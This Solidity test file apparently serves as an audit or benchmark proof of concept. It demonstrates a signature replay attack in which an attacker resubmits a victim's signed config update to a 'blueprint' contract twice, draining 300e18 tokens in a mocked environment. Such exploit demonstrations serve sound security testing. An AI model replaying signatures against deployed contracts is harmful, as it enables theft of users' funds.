// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_456_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address attacker = address(0xBAD);
        _attacker(attacker);

        _setupPayment();

        (address victim, uint256 pk) = _setupVictim();
        _victim(victim);
        _protocol(address(blueprint));

        bytes32 requestID = blueprint.getLatestDeploymentRequestID(victim);
        string memory config = "updated_config";
        bytes memory sig = _signUpdate(pk, config);

        // Victim's legitimate update (pays 100e18)
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, requestID, config, sig);

        // Attacker replays the same signature twice (pays 200e18 more)
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, requestID, config, sig);
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, requestID, config, sig);

        assertEq(mockToken.balanceOf(victim), 700e18, "victim should lose 300e18");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _setupVictim() private returns (address victim, uint256 pk) {
        pk = 0xB0B;
        victim = vm.addr(pk);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(victim);
        blueprint.createAgentWithToken(projectId, "proposal", workerAddress, "url", address(mockToken));
    }

    function _signUpdate(uint256 pk, string memory config) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, config, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
